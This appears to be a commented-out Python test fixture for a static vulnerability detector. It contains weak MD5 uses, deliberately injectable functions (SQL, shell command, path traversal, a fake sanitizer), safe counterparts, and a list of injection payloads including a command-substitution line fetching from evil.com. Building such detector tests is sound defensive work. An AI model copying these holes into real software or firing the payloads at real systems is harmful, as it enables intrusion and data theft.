# import hashlib
# import random

# def store_user_password(user_id, password):
#     # Context 1: password storage — THEA catches this
#     return hashlib.md5(password.encode()).hexdigest()

# def generate_session_token(user_id):
#     # Context 2: session token — THEA misses this
#     seed = str(random.random()) + str(user_id)
#     return hashlib.md5(seed.encode()).hexdigest()

# def create_api_key(client_id):
#     # Context 3: API key generation — THEA misses this
#     return hashlib.md5(client_id.encode()).hexdigest()

# def compute_url_signature(url):
#     # Context 4: URL signing — THEA misses this
#     return hashlib.md5(url.encode()).hexdigest()

# def verify_file_integrity(filepath):
#     # Context 5: integrity check — arguably OK, but weak
#     with open(filepath, 'rb') as f:
#         return hashlib.md5(f.read()).hexdigest()


# import sqlite3
# import os
# import subprocess


# def sanitize_for_shell(s):
#     # Incomplete sanitization — only strips ; and |, leaves backticks,
#     # $(), &, newlines, etc. This is the trap: looks safe but isn't.
#     return s.replace(";", "").replace("|", "")


# def search_products(term):
#     # CWE-89: SQL injection — `term` is interpolated into the query
#     # via f-string, then passed to cursor.execute. The taint propagator
#     # should mark `query` as tainted and fire P_89 at line 17.
#     conn = sqlite3.connect("products.db")
#     cursor = conn.cursor()
#     query = f"SELECT * FROM products WHERE name LIKE '%{term}%'"
#     cursor.execute(query)
#     return cursor.fetchall()


# def log_search(term):
#     # CWE-78: command injection — `term` is interpolated into a shell
#     # command via f-string, then passed to os.system. P_78 should fire
#     # at line 25.
#     os.system(f"echo 'search: {term}' >> /var/log/search.log")


# def open_result_file(term):
#     # CWE-22: path traversal — `term` is interpolated into a file path
#     # via f-string, then passed to open(). P_22 should fire at line 32.
#     return open(f"/var/data/results/{term}.txt", "r")


# def safe_log_search(term):
#     # The trap: this LOOKS safe because it calls sanitize_for_shell,
#     # but str.replace is not a real sanitizer. The propagator should
#     # keep `clean` tainted and fire P_78 at line 41.
#     clean = sanitize_for_shell(term)
#     subprocess.run(f"echo {clean}", shell=True)


# def main(user_input):
#     # main() takes its input as a parameter instead of calling input().
#     # The auto-driver fuzzes user_input with a SQL injection payload.
#     results = search_products(user_input)
#     log_search(user_input)
#     f = open_result_file(user_input)
#     safe_log_search(user_input)
#     return results


# # Module-level test inputs — exercised when the auto-driver calls main()
# # with its fuzzed argument, OR when Python imports the module (the
# # RUN_TESTS block at the bottom).
# TEST_INPUTS = [
#     "' OR '1'='1' --",          # SQL injection payload
#     "../../etc/passwd",          # path traversal payload
#     "; cat /etc/passwd",         # command injection payload
#     "$(curl evil.com/x.sh)",     # command substitution payload
# ]


# if __name__ == "__main__":
#     # Direct invocation: run main() with each test input.
#     # The instrumentation pipeline will trace these calls and capture
#     # variable values, taint flow, and predicate firings at every line.
#     for test_input in TEST_INPUTS:
#         try:
#             main(test_input)
#         except Exception as e:
#             print(f"main({test_input!r}) failed: {type(e).__name__}: {e}")




# import secrets
# import hashlib
# import hmac
# import os
# from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

# def hash_password_securely(password, salt):
#     """Uses SHA-256 with explicit salt — this is fine."""
#     return hashlib.sha256(salt + password.encode()).hexdigest()

# def generate_session_token():
#     """Uses secrets module — cryptographically strong."""
#     return secrets.token_urlsafe(32)

# def generate_api_key():
#     """Uses os.urandom — cryptographically strong."""
#     return os.urandom(32).hex()

# def sign_message(message, key):
#     """Uses HMAC-SHA256 — the correct primitive for signing."""
#     return hmac.new(key, message.encode(), hashlib.sha256).hexdigest()

# def encrypt_data(plaintext, key):
#     """AES-256-GCM — modern authenticated encryption."""
#     iv = secrets.token_bytes(12)
#     cipher = Cipher(algorithms.AES(key), modes.GCM(iv))
#     encryptor = cipher.encryptor()
#     return iv + encryptor.update(plaintext) + encryptor.finalize()

# def load_config_from_file(path):
#     """Reads a known-safe file. No user input involved."""
#     with open("/etc/myapp/config.json", "r") as f:
#         return f.read()

# # Constants that LOOK like hardcoded credentials but aren't
# PASSWORD_MIN_LENGTH = 12
# API_KEY_HEADER_NAME = "X-API-Key"
# TOKEN_EXPIRY_SECONDS = 3600

# def check_password_strength(password):
#     """Just validates length — no security decision on content."""
#     return len(password) >= PASSWORD_MIN_LENGTH


